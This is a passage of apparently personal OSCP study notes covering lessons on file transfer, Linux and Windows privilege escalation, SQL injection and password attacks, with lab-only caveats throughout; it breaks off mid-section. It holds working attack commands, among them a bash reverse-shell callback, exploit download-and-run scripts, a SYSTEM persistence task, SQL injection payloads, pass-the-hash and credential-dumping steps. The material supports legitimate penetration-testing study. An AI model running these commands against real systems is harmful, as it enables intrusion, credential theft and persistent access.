If http Is Nothing Then
    WScript.Echo "No supported HTTP COM component is available."
    WScript.Quit 1
End If

http.Open "GET", strURL, False
http.Send
If http.Status < 200 Or http.Status >= 300 Then
    WScript.Echo "HTTP request failed: " & http.Status
    WScript.Quit 1
End If

Set stream = CreateObject("ADODB.Stream")
stream.Type = 1
stream.Open
stream.Write http.ResponseBody
stream.SaveToFile strFile, 2
stream.Close
Set stream = Nothing
Set http = Nothing
```

Supplemental isolated-lab HTTP server setup on Kali (stage only the authorized file):

```bash
mkdir -p /tmp/http-root
cp ./exploit.exe /tmp/http-root/
python3 -m http.server 8000 --directory /tmp/http-root
```

After placing the script on Windows, run:

```cmd
cscript /nologo wget.vbs http://192.0.2.10:8000/exploit.exe exploit.exe
dir exploit.exe
```

Replace the documentation IP with the reachable lab HTTP server. The lesson reports 28,672 bytes for its sample; that is not an expected size for another file. This version writes the response as binary through `ADODB.Stream`, checks for a successful HTTP status, and overwrites an existing destination. Verify size and, when available, compare SHA-256:

```cmd
certutil -hashfile exploit.exe SHA256
```

The example uses plain HTTP and has no TLS validation; use only in a controlled authorized lab and check current exam rules before use.


<a id="pwk-080"></a>
### PWK-080 — Powershell Transfers — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-080 #oscp/bok/information-gathering/active #oscp/powershell-transfers [Summary commands](080%20-%20Powershell%20Transfers%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Adjacent, partial Living off the Land examples; file transfer is not a standalone current BOK objective.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Create `wget.ps1` on the authorized Windows lab target:

```powershell
$webclient = New-Object System.Net.WebClient
$url = "http://192.0.2.10:8000/exploit.exe"
$file = "new-exploit.exe"
$webclient.DownloadFile($url, $file)
```

Serve the approved file from Kali in a separate terminal, then run on Windows:

```bash
mkdir -p /tmp/http-root
cp ./exploit.exe /tmp/http-root/
python3 -m http.server 8000 --directory /tmp/http-root
```

```cmd
powershell.exe -NoLogo -NonInteractive -NoProfile -File wget.ps1
dir new-exploit.exe
```

The IP, port, and filenames are documentation/lab values; replace them with authorized values. The video also uses `-ExecutionPolicy Bypass`; do not add it unless allowed by the environment and current exam rules. Microsoft marks `WebClient` obsolete for new development.


## Linux Privilege Escalation

**Exam area:** `#oscp/bok/linux-privilege-escalation`. Partial support for manual Linux enumeration and one historical kernel/cron example; exploit details remain build-specific.

<a id="pwk-082"></a>
### PWK-082 — Linux root — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-082 #oscp/bok/linux-privilege-escalation #oscp/linux-root [Summary commands](082%20-%20Linux%20root%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for manual Linux enumeration and one historical kernel/cron example; exploit details remain build-specific.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

```bash
# Target-side evidence collection. These values identify this lab, not an exploit match.
cat /etc/issue
uname -a
id

# Kali-side local index search for the historical lesson example.
searchsploit mempodipper

# After reviewing a matching source in an isolated lab, build and inspect it.
gcc exploit.c -o exploit
file exploit

# Record the starting identity.
id
```

**Isolated historical lab only:** after source review and a confirmed match, run `./exploit` and then `id`. The course’s CVE-2012-0056 exploit can crash the host; do not use it on an unrelated target. `exploit.c` is the lesson’s local filename, not a supplied universal source file.

```bash
# Isolated historical lab only; run only after verifying source and target match.
./exploit
id
```


<a id="pwk-085"></a>
### PWK-085 — Linux Weak Services — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-085 #oscp/bok/linux-privilege-escalation #oscp/linux-weak-services [Summary commands](085%20-%20Linux%20Weak%20Services%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for manual Linux enumeration and one historical kernel/cron example; exploit details remain build-specific.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Use only against authorized targets. `/etc/cron.hourly/my-cleanup.sh` is the course lab path; `192.0.2.10:443` is a documentation callback to replace with your authorized lab listener address.

### Find world-writable files

```bash
find / -perm -0002 ! -type l -ls 2>/dev/null
```

### Inspect a candidate

```bash
ls -l /etc/cron.hourly/my-cleanup.sh
```

Shows owner, mode, and path metadata. Establish schedule and execution user separately.

### Review cron configuration

```bash
cat /etc/crontab
ls -la /etc/cron.hourly/
```

Review system cron configuration and the hourly directory; actual schedules and paths vary.

### Listener for the lab callback

```bash
nc -lvnp 443
```

### Bash callback line — isolated authorized lab only

```bash
bash -i >& /dev/tcp/192.0.2.10/443 0>&1
```

Replace `192.0.2.10` with the authorized listener address; the port must match. This requires Bash `/dev/tcp` support and scheduled execution.

### Verify session identity

```bash
id
whoami
```


<a id="pwk-139"></a>
### PWK-139 — Simulated Pentest — Verify Kernel Escalation and Internal Services

**Search tags:** #oscp/clip/pwk-139 #oscp/bok/linux-privilege-escalation #oscp/privilege-escalation [Summary commands](139%20-%20Simulated%20Pentest%20%E2%80%94%20Verify%20Kernel%20Escalation%20and%20Internal%20Services.md#commands) · Detailed lesson

**BOK alignment:** Partial support for manual Linux enumeration and one historical kernel/cron example; exploit details remain build-specific.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

**Historical lab-only reproduction:** Mempodipper / Exploit-DB 18411 for the course's Ubuntu 11.10, 32-bit kernel `3.0.0-12-generic`. Use only in a disposable matching VM; never run on production or exam infrastructure without explicit authorization.

```bash
cat /etc/issue
uname -a
id
cd /tmp
wget -O gimmeroot.c https://www.exploit-db.com/download/18411
gcc gimmeroot.c -o gimmeroot
./gimmeroot
id
```

The clip used the legacy HTTP download URL; HTTPS is used here. The compile step creates `gimmeroot`; executing it attempts local kernel escalation. Verify `uid=0(root)` with the final `id`; compilation alone proves nothing. The OS/kernel/architecture precondition is essential, and running this exploit may crash the VM.


## Windows Privilege Escalation

**Exam area:** `#oscp/bok/windows-privilege-escalation`. Partial support for Windows privilege, service, scheduled-task, or sensitive-information checks; verify host-specific prerequisites.

<a id="pwk-083"></a>
### PWK-083 — Windows SYSTEM — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-083 #oscp/bok/windows-privilege-escalation #oscp/windows-system [Summary commands](083%20-%20Windows%20SYSTEM%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for Windows privilege, service, scheduled-task, or sensitive-information checks; verify host-specific prerequisites.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Check the current account before and after an authorized lab attempt:

```cmd
whoami
```

**Historical XP/Server 2003 lab only:** the lesson’s packaged exploit is invoked with its Server 2003 mode, then the returned shell is checked:

```cmd
ms11-080.exe -o 2K3
whoami
```

Expected lab proof is `nt authority\\system`. The PyInstaller packaging command was not legible enough to reproduce. Do not run this obsolete exploit against modern or unrelated systems.


<a id="pwk-084"></a>
### PWK-084 — Windows Weak Services — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-084 #oscp/bok/windows-privilege-escalation #oscp/windows-weak-services [Summary commands](084%20-%20Windows%20Weak%20Services%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for Windows privilege, service, scheduled-task, or sensitive-information checks; verify host-specific prerequisites.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

These read-only checks correspond to the lesson’s ScsiAccess service and Photodex lab path:

```cmd
whoami /all
sc qc ScsiAccess
icacls "C:\Program Files\Photodex\ProShow Producer\ScsiAccess.exe"
```

`whoami /all` establishes the current account/groups; `sc qc` identifies the service binary path and run account; `icacls` checks the exact file ACL. On another host, substitute the service and path found during enumeration. Replace or restart a service binary only in an authorized isolated lab; an administrator triggers the service in the video.


<a id="pwk-141"></a>
### PWK-141 — Simulated Pentest — Find and Validate GPP cpassword Values

**Search tags:** #oscp/clip/pwk-141 #oscp/bok/windows-privilege-escalation #oscp/domain-privileges [Summary commands](141%20-%20Simulated%20Pentest%20%E2%80%94%20Find%20and%20Validate%20GPP%20cpassword%20Values.md#commands) · Detailed lesson

**BOK alignment:** Partial support for Windows privilege, service, scheduled-task, or sensitive-information checks; verify host-specific prerequisites.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The lesson maps `Z:` to the lab domain controller and searches Group Policy XML. Replace the controller with one confirmed in-scope name:

```cmd
net use Z: \\dc01\SYSVOL
dir /s Z:\groups.xml
findstr /s /i "cpassword" Z:\*.xml
```

On Kali, pass the `cpassword` attribute value from the authorized XML to the installed tool:

```bash
gpp-decrypt 'CPASSWORD_VALUE_FROM_XML'
```

`CPASSWORD_VALUE_FROM_XML` must be the exact encrypted attribute value; the video’s real value and decrypted password are intentionally not copied. The commands reproduce the discovery/decryption sequence; protect the output and verify credentials only within scope. See PWK-141 transcript and lesson note.


<a id="pwk-143"></a>
### PWK-143 — Simulated Pentest — Scheduled Task Persistence and Session Verification

**Search tags:** #oscp/clip/pwk-143 #oscp/bok/windows-privilege-escalation #oscp/backdoors [Summary commands](143%20-%20Simulated%20Pentest%20%E2%80%94%20Scheduled%20Task%20Persistence%20and%20Session%20Verification.md#commands) · Detailed lesson

**BOK alignment:** Partial support for Windows privilege, service, scheduled-task, or sensitive-information checks; verify host-specific prerequisites.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

**Disposable Windows lab only; this installs repeat execution.** Use a benign test executable at `C:\Lab\callback.exe`; do not run the command on an assessment host.

```cmd
whoami
schtasks /create /ru SYSTEM /sc MINUTE /mo 10 /tn LabCallback /tr "C:\Lab\callback.exe" /f
schtasks /query /tn LabCallback /v /fo LIST
```

`/sc MINUTE /mo 10` schedules every ten minutes; `/ru SYSTEM` selects the task account; `/tr` identifies the executable. The course task name and payload path are not reused. Keep a matching lab handler active, then inspect `sessions -l` and `getuid` in each session. Remove the task after testing:

```cmd
schtasks /delete /tn LabCallback /f
```

See the PWK-143 transcript and lesson note for the sequence. No exam persistence use is implied.


<a id="pwk-146"></a>
### PWK-146 — Simulated Pentest — Validate MS12-042 Escalation Preconditions

**Search tags:** #oscp/clip/pwk-146 #oscp/bok/windows-privilege-escalation #oscp/getting-admin [Summary commands](146%20-%20Simulated%20Pentest%20%E2%80%94%20Validate%20MS12-042%20Escalation%20Preconditions.md#commands) · Detailed lesson

**BOK alignment:** Partial support for Windows privilege, service, scheduled-task, or sensitive-information checks; verify host-specific prerequisites.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Use the source's non-destructive checks to establish host and patch context. The historical exploit upload/execute and credential-dumping steps are not reproduced.

```text
sysinfo
getuid
shell
```

In the Windows shell, check the specific hotfix shown in the lesson:

```cmd
wmic qfe | find "KB2709715"
```

No matching line means this query did not return that hotfix; it does not alone prove exploitability. After any authorized test, run `getuid` again and compare against the initial identity.


## Client-Side Attacks

**Exam area:** `#oscp/bok/client-side-attacks`. Supporting or partial context; the legacy Java/Citrix examples do not represent the full current client-side objectives.

<a id="pwk-086"></a>
### PWK-086 — Client-Side Attacks — Identify Vulnerable Client Software

**Search tags:** #oscp/clip/pwk-086 #oscp/bok/client-side-attacks #oscp/client-side-attacks [Summary commands](086%20-%20Client-Side%20Attacks%20%E2%80%94%20Identify%20Vulnerable%20Client%20Software.md#commands) · Detailed lesson

**BOK alignment:** Supporting or partial context; the legacy Java/Citrix examples do not represent the full current client-side objectives.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The source-supported Windows check observes whether TCP/4444 is listening in the old lab; it does not execute the exploit or prove access.

```cmd
netstat -an | find "4444"
```

Run before and after an authorized isolated lab test. A `LISTENING` line indicates a local listening socket; identify the process and verify access separately. Do not use the historical exploit delivery steps as an exam command sequence.


<a id="pwk-087"></a>
### PWK-087 — Replacing Shellcode — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-087 #oscp/bok/client-side-attacks #oscp/replacing-shellcode [Summary commands](087%20-%20Replacing%20Shellcode%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting or partial context; the legacy Java/Citrix examples do not represent the full current client-side objectives.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The source note omits the payload-generation command and bytes because this clip modifies a legacy browser exploit. The source-backed, safe check is the size calculation:

```bash
printf '%s\n' "$((342 - 324))"
```

Expected result: `18`. Recalculate with the actual required and generated lengths; do not reuse the lab’s 342/324 values for another exploit.


<a id="pwk-088"></a>
### PWK-088 — Java Applets — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-088 #oscp/bok/client-side-attacks #oscp/java-applets [Summary commands](088%20-%20Java%20Applets%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting or partial context; the legacy Java/Citrix examples do not represent the full current client-side objectives.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

No exam-relevant command is needed: this clip demonstrates a user accepting a signed Java applet that downloads and runs code. The study takeaway is to recognize and respect the trust warning; no applet-building or delivery commands are included.


<a id="pwk-140"></a>
### PWK-140 — Simulated Pentest — Client-Side Trust and Consent Boundary

**Search tags:** #oscp/clip/pwk-140 #oscp/bok/client-side-attacks #oscp/client-side [Summary commands](140%20-%20Simulated%20Pentest%20%E2%80%94%20Client-Side%20Trust%20and%20Consent%20Boundary.md#commands) · Detailed lesson

**BOK alignment:** Supporting or partial context; the legacy Java/Citrix examples do not represent the full current client-side objectives.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The clip's legacy commands generate and deliver an encoded reverse-HTTP payload through a modified Java applet; those deployment/evasion steps are not reproduced. For an explicitly authorized lab session, the useful post-callback checks are:

```text
getuid
ipconfig
```

Run these in the Meterpreter session to identify its account and internal interfaces. Neither proves elevation. Source sequence: PWK-140 transcript, detailed lesson.


<a id="pwk-145"></a>
### PWK-145 — Simulated Pentest — Citrix Published-Application Boundary

**Search tags:** #oscp/clip/pwk-145 #oscp/bok/client-side-attacks #oscp/breaking-citrix [Summary commands](145%20-%20Simulated%20Pentest%20%E2%80%94%20Citrix%20Published-Application%20Boundary.md#commands) · Detailed lesson

**BOK alignment:** Supporting or partial context; the legacy Java/Citrix examples do not represent the full current client-side objectives.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The reverse-payload delivery portion is omitted. These benign checks reproduce the video's post-breakout identity and patch assessment in a controlled lab:

```cmd
whoami
ipconfig
wmic qfe | find "KB2709715"
```

`whoami` identifies the account, `ipconfig` records the Citrix host's network context, and the final command searches installed hotfixes for the historical MS12-042 update. No output is not proof the host is vulnerable; validate OS/build and patch applicability. See the PWK-145 transcript and lesson note.


## Web Application Attacks

**Exam area:** `#oscp/bok/introduction-to-web-applications/xss`. Partial support for basic XSS identification in a controlled training application.

<a id="pwk-089"></a>
### PWK-089 — Web Application Attacks — Stored Cross-Site Scripting

**Search tags:** #oscp/clip/pwk-089 #oscp/bok/introduction-to-web-applications/xss #oscp/web-application-attacks [Summary commands](089%20-%20Web%20Application%20Attacks%20%E2%80%94%20Stored%20Cross-Site%20Scripting.md#commands) · Detailed lesson

**BOK alignment:** Partial support for basic XSS identification in a controlled training application.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The clip uses a browser form, not a terminal command. In an authorized local lab, the harmless proof string is:

```html
<script>alert("XSS")</script>
```

Enter it only into the lab’s stored-comment field, revisit the page, and confirm the alert. It does not collect data or prove account takeover. Follow the linked lesson for output-encoding references.


## Common Web Application Attacks

**Exam area:** `#oscp/bok/common-web-application-attacks/file-inclusion`. Partial support for understanding local file inclusion; the historical exploit paths are application-specific.

<a id="pwk-090"></a>
### PWK-090 — Local File Inclusion — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-090 #oscp/bok/common-web-application-attacks/file-inclusion #oscp/local-file-inclusion [Summary commands](090%20-%20Local%20File%20Inclusion%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for understanding local file inclusion; the historical exploit paths are application-specific.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

These checks inspect the lab source and verify normal request/configuration behavior; replace the host/path with an authorized application.

```bash
php -v
php -i | grep -i allow_url_include
curl -i -G 'http://192.0.2.10/guestbook/index.php' --data-urlencode 'LANG=en'
```

`php -i` reports command-line settings, which may differ from the web server. `LANG=en` is a normal baseline value, not an exploit string. The historical null-byte and log-poisoning requests are not reproduced.


## SQL Injection Attacks

**Exam area:** `#oscp/bok/sql-injection-attacks`. Partial manual SQLi practice. PWK-096 shows SQLmap, which the current Exam Guide prohibits.

<a id="pwk-091"></a>
### PWK-091 — SQL Injection — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-091 #oscp/bok/sql-injection-attacks #oscp/sql-injection [Summary commands](091%20-%20SQL%20Injection%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial manual SQLi practice. PWK-096 shows SQLmap, which the current Exam Guide prohibits.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

PWK 91 introduces the concept but shows no request, payload, or command. Use the linked manual SQL injection study sheet after identifying the authorized endpoint and parameter. Do not use `sqlmap`; the current OffSec Exam Guide prohibits it.


<a id="pwk-092"></a>
### PWK-092 — Authentication Bypass — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-092 #oscp/bok/sql-injection-attacks #oscp/authentication-bypass [Summary commands](092%20-%20Authentication%20Bypass%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial manual SQLi practice. PWK-096 shows SQLmap, which the current Exam Guide prohibits.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

**Authorized training login only.** Enter this exact value in the username field after recording the baseline; use a dummy password:

```text
any' OR 1=1 LIMIT 1;#
```

`OR 1=1` makes the condition true, `LIMIT 1` matches the lesson app’s one-row session check, and `#` comments out the remaining MySQL query. This is specific to the vulnerable course query; do not try it against systems outside scope. See the linked manual SQLi sheet for troubleshooting.


<a id="pwk-093"></a>
### PWK-093 — Error Based Enum — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-093 #oscp/bok/sql-injection-attacks #oscp/error-based-enum [Summary commands](093%20-%20Error%20Based%20Enum%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial manual SQLi practice. PWK-096 shows SQLmap, which the current Exam Guide prohibits.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

**MySQL lab inputs only.** Enter these in the vulnerable `id` parameter shown in the course lab. They demonstrate column discovery, visible-position discovery, and a narrow version check; use only if authorized.

```text
738 ORDER BY 6
738 ORDER BY 7
738 UNION ALL SELECT 1,2,3,4,5,6
738 UNION ALL SELECT 1,2,3,4,@@version,6
```

Expected in this specific lab: `ORDER BY 6` succeeds, `ORDER BY 7` reports an invalid column, and the page renders the fifth `UNION` value. If the endpoint/query differs, these values do not apply. For schema or data enumeration, use the shared study sheet and minimum necessary evidence; do not dump credentials by default.


<a id="pwk-094"></a>
### PWK-094 — Blind SQL Injection — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-094 #oscp/bok/sql-injection-attacks #oscp/blind-sql-injection [Summary commands](094%20-%20Blind%20SQL%20Injection%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial manual SQLi practice. PWK-096 shows SQLmap, which the current Exam Guide prohibits.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

**MySQL training application only.** These are values for the authorized `id` parameter in the course-style numeric query; adapt only after confirming the query context. Compare one request at a time:

```text
738 AND 1=1
738 AND 1=2
738-IF(MID(@@version,1,1)='5',SLEEP(5),0)
738-IF(MID(@@version,1,1)='4',SLEEP(5),0)
```

The first pair should produce different page behavior if the condition is evaluated; the second pair should delay only for the matching version character. Establish a normal timing baseline first. Do not run repeated delays or proceed to the separate file-write/web-shell demonstration. `sqlmap` is prohibited by the current exam guide.


<a id="pwk-095"></a>
### PWK-095 — Attack Proxies — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-095 #oscp/bok/sql-injection-attacks #oscp/attack-proxies [Summary commands](095%20-%20Attack%20Proxies%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial manual SQLi practice. PWK-096 shows SQLmap, which the current Exam Guide prohibits.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

This is a browser/proxy workflow, not a shell-command lesson. In Burp Community use **Proxy → Intercept → Intercept on**, submit the form, edit only the POST body field `lang=en` to `lang=%27`, then **Forward**. Compare the returned response with the saved baseline; do not treat one error as proof beyond the input affecting the query.


<a id="pwk-096"></a>
### PWK-096 — SQLMap — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-096 #oscp/bok/sql-injection-attacks #oscp/sqlmap [Summary commands](096%20-%20SQLMap%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial manual SQLi practice. PWK-096 shows SQLmap, which the current Exam Guide prohibits.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Historical lesson command for recognition only. SQLmap is prohibited in the OSCP exam; do not execute this command against exam targets:

### Historical SQLmap command — prohibited in the exam

```bash
sqlmap -u 'http://192.0.2.18/comment.php?id=738' --dbms=mysql --dump --threads=5
```


## Password Attacks

**Exam area:** `#oscp/bok/password-attacks`. Partial support for password attack and offline hash workflow; service-specific online attempts require explicit scope and current tool rules.

<a id="pwk-097"></a>
### PWK-097 — Password Attacks — Wordlist Selection

**Search tags:** #oscp/clip/pwk-097 #oscp/bok/password-attacks #oscp/password-attacks [Summary commands](097%20-%20Password%20Attacks%20%E2%80%94%20Wordlist%20Selection.md#commands) · Detailed lesson

**BOK alignment:** Partial support for password attack and offline hash workflow; service-specific online attempts require explicit scope and current tool rules.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

PWK 97 shows this exact inventory command; it inspects available files and does not start password guessing:

```bash
ls -l /usr/share/wordlists/
file /usr/share/wordlists/rockyou.txt.gz
```

The second line is a supplemental check of the lesson’s compressed example. Installed lists vary; do not assume `rockyou.txt.gz` exists on every Kali image.


<a id="pwk-098"></a>
### PWK-098 — Crunch — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-098 #oscp/bok/password-attacks #oscp/crunch [Summary commands](098%20-%20Crunch%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for password attack and offline hash workflow; service-specific online attempts require explicit scope and current tool rules.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

```bash
# Bounded example: generate all four-digit PIN candidates (10,000 lines).
crunch 4 4 0123456789 -o /tmp/pin4.txt
wc -l /tmp/pin4.txt

# Offline authorized NTLM practice; hashes.txt must contain a valid NTLM hash file.
john --format=NT --wordlist=/tmp/pin4.txt hashes.txt
john --show --format=NT hashes.txt
```

Do not run the lesson’s 8-character pattern command as written: its estimated 160 GB output can fill the disk. Generate candidates only from a narrow, evidence-based pattern. Online attempts require separate authorization and rate limits.


<a id="pwk-099"></a>
### PWK-099 — PWdump and FGdump — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-099 #oscp/bok/password-attacks #oscp/pwdump-and-fgdump [Summary commands](099%20-%20PWdump%20and%20FGdump%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for password attack and offline hash workflow; service-specific online attempts require explicit scope and current tool rules.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

`whoami` is the clip’s access-context check. FGdump itself is retained only as a historical Windows Server 2008 lab invocation; it reads protected credential data and is not an exam recommendation.

```bash
whoami
```

**Isolated historical lab only, with authorized Administrator access:**

```cmd
fgdump.exe
```

Inspect the output file and treat the hashes as sensitive. Do not run the tool against exam targets or systems outside the explicit lab scope.


<a id="pwk-100"></a>
### PWK-100 — WCE — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-100 #oscp/bok/password-attacks #oscp/wce [Summary commands](100%20-%20WCE%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for password attack and offline hash workflow; service-specific online attempts require explicit scope and current tool rules.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

```bash
# Offline authorized NTLM hash file; confirm the file and wordlist paths first.
john --format=NT --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show --format=NT hashes.txt
```

John's unqualified `john hashes.txt` is the course’s exploratory run, but it can choose an unintended/default attack. Prefer the explicit wordlist command above. WCE’s memory credential extraction command is omitted from the exam workflow; it is historical lab-only content.


<a id="pwk-101"></a>
### PWK-101 — Passing the Hash — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-101 #oscp/bok/password-attacks #oscp/passing-the-hash [Summary commands](101%20-%20Passing%20the%20Hash%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for password attack and offline hash workflow; service-specific online attempts require explicit scope and current tool rules.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

**Historical course lab only.** Replace the hash pair and documentation IP with authorized values; `pth-winexe` is not named in the current Exam Guide.

```bash
export SMBHASH='LM_HASH:NTLM_HASH'
pth-winexe -U 'Administrator' //192.0.2.10 cmd
```

At the returned Windows prompt, `whoami` checks the session identity. Do not use the literal `LM_HASH:NTLM_HASH`; substitute only the complete pair obtained through an authorized path. This legacy method is not an exam recommendation.


<a id="pwk-102"></a>
### PWK-102 — Password Profiling — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-102 #oscp/bok/password-attacks #oscp/password-profiling [Summary commands](102%20-%20Password%20Profiling%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for password attack and offline hash workflow; service-specific online attempts require explicit scope and current tool rules.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

```bash
# Documentation address; replace with an authorized website.
cewl http://192.0.2.10/ -m 6 -w candidate-seeds.txt
grep -x 'nanobots' candidate-seeds.txt
```

Before generation, add the lesson’s narrow rule under the existing `[List.Rules:Wordlist]` section in John’s configuration:

```text
$[0-9]$[0-9]
```

Then generate and inspect candidates:

```bash
# Applies configured wordlist rules and writes candidates without testing hashes.
john --wordlist=candidate-seeds.txt --rules --stdout > candidates.txt
wc -l candidates.txt
grep -x 'nanobots93' candidates.txt
```

The site and terms above are fictional examples. John’s output depends on the configured rule set; verify the two-digit rule before generation and keep the resulting list bounded. A matching line is not a recovered password.


<a id="pwk-103"></a>
### PWK-103 — Online Attacks — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-103 #oscp/bok/password-attacks #oscp/online-attacks [Summary commands](103%20-%20Online%20Attacks%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for password attack and offline hash workflow; service-specific online attempts require explicit scope and current tool rules.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

No executable command is shown: PWK 103 only explains that online tools must construct service-specific authentication requests. Use the next service-specific lesson for concrete syntax, then check its scope, rate-limit, and exam restrictions before use.


<a id="pwk-104"></a>
### PWK-104 — Medusa — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-104 #oscp/bok/password-attacks #oscp/medusa [Summary commands](104%20-%20Medusa%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for password attack and offline hash workflow; service-specific online attempts require explicit scope and current tool rules.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

**Historical course-lab command, not confirmed exam-permitted.** Current installations use `-t` for concurrent logins; verify `medusa -h`/module help and use only with explicit authorization and known attempt limits.

```bash
medusa -h 192.0.2.10 -u admin -P /tmp/candidates.txt -M http -m DIR:/admin -t 1
medusa -M http -q
```

`192.0.2.10`, `admin`, and `/tmp/candidates.txt` are example values to replace in an authorized lab. `-t 1` keeps concurrent logins low; it does not prevent lockouts or make the command exam-approved. The lesson’s source form uses `-T 20`, whose current meaning differs.


<a id="pwk-105"></a>
### PWK-105 — Ncrack — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-105 #oscp/bok/password-attacks #oscp/ncrack [Summary commands](105%20-%20Ncrack%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for password attack and offline hash workflow; service-specific online attempts require explicit scope and current tool rules.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

**Authorized lab only; Ncrack permission is not established for the exam.** This source-aligned example uses one connection and a small candidate file:

